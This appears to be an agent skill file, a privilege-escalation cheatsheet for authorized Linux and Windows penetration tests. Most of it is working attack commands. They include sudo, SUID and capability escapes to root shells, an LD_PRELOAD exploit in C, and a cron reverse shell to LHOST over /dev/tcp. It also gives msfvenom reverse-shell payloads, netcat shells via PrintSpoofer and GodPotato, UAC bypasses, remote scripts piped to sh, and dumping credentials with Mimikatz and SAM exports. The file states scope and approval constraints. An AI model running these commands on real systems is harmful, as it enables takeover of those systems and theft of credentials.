---
name: privilege-escalation-cheatsheet
description: >
  Linux privesc quick reference (SUID, sudo, capabilities, cron, kernel,
  Docker, PATH), Windows privesc quick reference (services, tokens, UAC,
  DLL, AlwaysInstallElevated, SeImpersonate), and enumeration tool commands
  (LinPEAS, WinPEAS, PowerUp).
  Use when performing privilege escalation or running enumeration scripts.
---

# Privilege Escalation Cheatsheet

## Purpose

Provide a comprehensive quick reference for privilege escalation techniques
on Linux and Windows systems during authorized penetration testing. Covers
manual enumeration commands, common escalation vectors, and automated
enumeration tool usage.

## Prerequisites

- Shell access to the target system (low-privilege user)
- Authorized penetration test with post-exploitation in scope
- Enumeration scripts available on the attack machine for transfer
- Understanding of the target OS version and patch level
- File transfer capability to/from the target system

## Core Workflow

### Phase 1 -- Linux Initial Enumeration

Gather system information to identify escalation opportunities.

1. Identify the current user and context:
   ```
   id
   whoami
   groups
   ```
2. System information:
   ```
   uname -a
   cat /etc/os-release
   hostname
   ```
3. Check sudo permissions:
   ```
   sudo -l
   ```
4. List SUID binaries:
   ```
   find / -perm -4000 -type f 2>/dev/null
   ```
5. List SGID binaries:
   ```
   find / -perm -2000 -type f 2>/dev/null
   ```
6. Check capabilities:
   ```
   getcap -r / 2>/dev/null
   ```
7. List cron jobs:
   ```
   crontab -l
   ls -la /etc/cron*
   cat /etc/crontab
   systemctl list-timers --all
   ```
8. Check writable directories in PATH:
   ```
   echo $PATH | tr ':' '\n' | xargs -I {} sh -c 'test -w {} && echo "WRITABLE: {}"'
   ```
9. Find world-writable files:
   ```
   find / -writable -type f 2>/dev/null | grep -v proc
   ```
10. Network information:
    ```
    ip addr
    ss -tlnp
    cat /etc/hosts
    ```
11. Running processes:
    ```
    ps auxww
    ```
12. Installed software:
    ```
    dpkg -l 2>/dev/null || rpm -qa 2>/dev/null
    ```

### Phase 2 -- Linux Escalation Vectors

Exploit identified misconfigurations for privilege escalation.

**SUID Binary Exploitation:**
1. Cross-reference SUID binaries with GTFOBins (https://gtfobins.github.io/):
   ```
   # Common exploitable SUID binaries
   /usr/bin/find -exec /bin/sh -p \;
   /usr/bin/vim -c ':!sh'
   /usr/bin/nmap --interactive   # (legacy versions)
   /usr/bin/env /bin/sh -p
   /usr/bin/awk 'BEGIN {system("/bin/sh")}'
   /usr/bin/python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
   ```

**Sudo Misconfigurations:**
1. Exploit sudo entries per GTFOBins:
   ```
   # sudo vim
   sudo vim -c ':!bash'

   # sudo find
   sudo find / -exec /bin/bash \;

   # sudo env
   sudo env /bin/bash

   # sudo awk
   sudo awk 'BEGIN {system("/bin/bash")}'

   # sudo less/more
   sudo less /etc/passwd   # then type !bash

   # sudo tar
   sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

   # sudo python3
   sudo python3 -c 'import os; os.system("/bin/bash")'

   # LD_PRELOAD exploitation (if env_keep+=LD_PRELOAD)
   cat > /tmp/privesc.c << 'EOF'
   #include <stdio.h>
   #include <stdlib.h>
   void _init() { unsetenv("LD_PRELOAD"); setuid(0); system("/bin/bash -p"); }
   EOF
   gcc -fPIC -shared -nostartfiles -o /tmp/privesc.so /tmp/privesc.c
   sudo LD_PRELOAD=/tmp/privesc.so <allowed-command>
   ```

**Linux Capabilities:**
1. Exploit capabilities:
   ```
   # cap_setuid on python3
   /usr/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

   # cap_setuid on perl
   /usr/bin/perl -e 'use POSIX qw(setuid); setuid(0); exec "/bin/bash";'

   # cap_dac_read_search (read any file)
   /usr/bin/tar czf /tmp/shadow.tar.gz /etc/shadow
   tar xzf /tmp/shadow.tar.gz

   # cap_net_bind_service (bind to low ports)
   # cap_sys_admin (mount, etc.)
   ```

**Cron Job Exploitation:**
1. Writable cron scripts:
   ```
   # Find cron jobs running as root with writable scripts
   cat /etc/crontab
   ls -la /etc/cron.d/
   # If a script is writable, inject a reverse shell
   echo 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1' >> /path/to/writable/cron/script.sh
   ```
2. Cron PATH exploitation:
   ```
   # If cron uses a relative path and a directory in PATH is writable
   echo '#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /writable/path/script-name
   chmod +x /writable/path/script-name
   # Wait for cron to execute, then:
   /tmp/rootbash -p
   ```
3. Cron wildcard injection (tar):
   ```
   # If cron runs: tar czf backup.tar.gz *
   echo "" > "/path/--checkpoint=1"
   echo "" > "/path/--checkpoint-action=exec=sh privesc.sh"
   echo '#!/bin/bash\ncp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /path/privesc.sh
   ```

**Kernel Exploits:**
1. Check kernel version and search for exploits:
   ```
   uname -r
   searchsploit linux kernel $(uname -r | cut -d'-' -f1)
   ```
2. Common kernel exploits (verify applicability before running):
   ```
   # DirtyPipe (CVE-2022-0847) - kernel 5.8 to 5.16.10
   # DirtyCow (CVE-2016-5195) - kernel < 4.8.3
   # PwnKit (CVE-2021-4034) - polkit pkexec
   ```

**Docker/Container Escalation:**
1. Check if user is in docker group:
   ```
   id | grep docker
   ```
2. Escalate via docker socket:
   ```
   docker run -v /:/mnt --rm -it alpine chroot /mnt bash
   ```
3. Check for exposed docker socket:
   ```
   ls -la /var/run/docker.sock
   ```

### Phase 3 -- Windows Initial Enumeration

Gather system information on Windows targets.

1. Current user and privileges:
   ```
   whoami /all
   net user %USERNAME%
   net localgroup administrators
   ```
2. System information:
   ```
   systeminfo
   hostname
   ```
3. Check for unquoted service paths:
   ```
   wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
   ```
4. List services with modifiable configurations:
   ```
   sc query state= all
   accesschk.exe /accepteula -ucqv * | findstr /i "SERVICE_ALL_ACCESS SERVICE_CHANGE_CONFIG"
   ```
5. Check for AlwaysInstallElevated:
   ```
   reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
   reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
   ```
6. Check for stored credentials:
   ```
   cmdkey /list
   dir C:\Users\*\AppData\Roaming\Microsoft\Credentials\*
   ```
7. Check current privileges for token impersonation:
   ```
   whoami /priv
   ```
8. Find writable directories:
   ```
   icacls "C:\Program Files" /findsid %USERNAME% /T
   ```
9. Scheduled tasks:
   ```
   schtasks /query /fo TABLE /nh
   ```
10. Network information:
    ```
    ipconfig /all
    netstat -ano
    arp -a
    ```

### Phase 4 -- Windows Escalation Vectors

Exploit identified misconfigurations on Windows systems.

**Service Exploitation:**
1. Unquoted service path:
   ```
   # If path is: C:\Program Files\Vulnerable App\service.exe
   # Place payload at: C:\Program Files\Vulnerable.exe
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe -o Vulnerable.exe
   # Copy to target and restart service
   sc stop VulnService
   sc start VulnService
   ```
2. Modifiable service binary:
   ```
   # Replace the service binary
   sc stop VulnService
   copy C:\temp\payload.exe "C:\path\to\service.exe"
   sc start VulnService
   ```
3. Modifiable service configuration:
   ```
   sc config VulnService binpath= "C:\temp\payload.exe"
   sc stop VulnService
   sc start VulnService
   ```

**Token Impersonation (SeImpersonatePrivilege):**
1. Using PrintSpoofer:
   ```
   PrintSpoofer.exe -i -c "cmd /c whoami"
   PrintSpoofer.exe -i -c "C:\temp\nc.exe LHOST LPORT -e cmd.exe"
   ```
2. Using GodPotato:
   ```
   GodPotato.exe -cmd "cmd /c whoami"
   GodPotato.exe -cmd "C:\temp\nc.exe LHOST LPORT -e cmd.exe"
   ```
3. Using JuicyPotatoNG:
   ```
   JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c C:\temp\rev.exe"
   ```

**UAC Bypass:**
1. Using fodhelper.exe:
   ```
   reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\temp\payload.exe" /f
   reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v "DelegateExecute" /t REG_SZ /d "" /f
   fodhelper.exe
   # Clean up
   reg delete "HKCU\Software\Classes\ms-settings" /f
   ```
2. Using eventvwr.exe:
   ```
   reg add "HKCU\Software\Classes\mscfile\Shell\Open\command" /d "C:\temp\payload.exe" /f
   eventvwr.exe
   reg delete "HKCU\Software\Classes\mscfile" /f
   ```

**DLL Hijacking:**
1. Identify missing DLLs using Process Monitor (filter for NAME NOT FOUND).
2. Create a malicious DLL:
   ```
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f dll -o hijack.dll
   ```
3. Place the DLL in the writable directory before the legitimate path.

**AlwaysInstallElevated:**
```
# Generate MSI payload
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi -o privesc.msi
# Install as SYSTEM
msiexec /quiet /qn /i C:\temp\privesc.msi
```

**Stored Credentials:**
```
# Run command as another user with stored credentials
runas /savecred /user:DOMAIN\admin "cmd /c C:\temp\rev.exe"
```

### Phase 5 -- Automated Enumeration Tools

Run comprehensive enumeration scripts to identify escalation paths.

**LinPEAS (Linux):**
```
# Transfer and run
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
# Or download and transfer manually
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
python3 -m http.server 8000  # on attacker
curl http://LHOST:8000/linpeas.sh | sh  # on target

# Run with output saved
./linpeas.sh -a 2>&1 | tee linpeas_output.txt
```

**WinPEAS (Windows):**
```
# Download and transfer
certutil -urlcache -split -f http://LHOST:8000/winPEASx64.exe winPEASx64.exe
.\winPEASx64.exe

# Run with output logging
.\winPEASx64.exe log=winpeas_output.txt
```

**PowerUp (Windows PowerShell):**
```
# Load and run all checks
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"

# Specific checks
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Get-UnquotedService"
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Get-ModifiableService"
```

**Linux Exploit Suggester:**
```
./linux-exploit-suggester.sh
# Or
perl linux-exploit-suggester-2.pl
```

**Windows Exploit Suggester:**
```
# From attacker machine with systeminfo output
python3 windows-exploit-suggester.py --database 2026-04-01-mssb.xlsx --systeminfo sysinfo.txt
```

**Seatbelt (Windows .NET):**
```
.\Seatbelt.exe -group=all -full
```

### Phase 6 -- Post-Exploitation After Escalation

Actions to take after achieving elevated privileges.

**Linux (root):**
```
# Dump password hashes
cat /etc/shadow

# Check for SSH keys
find / -name "id_rsa" -o -name "authorized_keys" 2>/dev/null

# Check bash history for credentials
cat /root/.bash_history
find /home -name ".bash_history" -exec cat {} \;

# Check for sensitive configuration files
find / -name "*.conf" -o -name "*.config" -o -name "*.ini" 2>/dev/null | xargs grep -l "password\|passwd\|secret\|key" 2>/dev/null
```

**Windows (SYSTEM/Admin):**
```
# Dump SAM hashes
reg save HKLM\SAM C:\temp\SAM
reg save HKLM\SYSTEM C:\temp\SYSTEM
# Transfer to attacker and extract with impacket
impacket-secretsdump -sam SAM -system SYSTEM LOCAL

# Or use Mimikatz
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Check for cached credentials
mimikatz.exe "privilege::debug" "lsadump::cache" "exit"
```

## Quick Reference

| Linux Vector | Key Command |
|-------------|-------------|
| SUID binaries | `find / -perm -4000 -type f 2>/dev/null` |
| Sudo permissions | `sudo -l` |
| Capabilities | `getcap -r / 2>/dev/null` |
| Cron jobs | `cat /etc/crontab; ls -la /etc/cron*` |
| Kernel version | `uname -a` |
| Docker group | `id \| grep docker` |
| World-writable | `find / -writable -type f 2>/dev/null` |
| LinPEAS | `curl -L URL/linpeas.sh \| sh` |

| Windows Vector | Key Command |
|---------------|-------------|
| Privileges | `whoami /priv` |
| Unquoted paths | `wmic service get name,pathname \| findstr /i /v """` |
| AlwaysInstallElevated | `reg query HKLM\...\Installer /v AlwaysInstallElevated` |
| Stored creds | `cmdkey /list` |
| Token impersonation | `PrintSpoofer.exe -i -c cmd` |
| UAC bypass | `fodhelper.exe` (after reg key setup) |
| WinPEAS | `.\winPEASx64.exe` |
| PowerUp | `Invoke-AllChecks` |

## Constraints

- Only escalate privileges on systems explicitly in scope
- Kernel exploits can crash systems -- test in lab first, obtain client approval
- Document all escalation paths found, even if not exploited
- Clean up any files, users, or registry keys created during escalation
- Avoid running automated scripts on production systems without client approval
- Some escalation vectors require service restarts -- confirm impact with client
- Token impersonation exploits depend on specific Windows versions and patches
- GTFOBins and LOLBAS are living references -- always check for current entries
- Credential material obtained must be handled per engagement data handling rules
- Report both the escalation vector and the root cause (misconfiguration, missing patch)
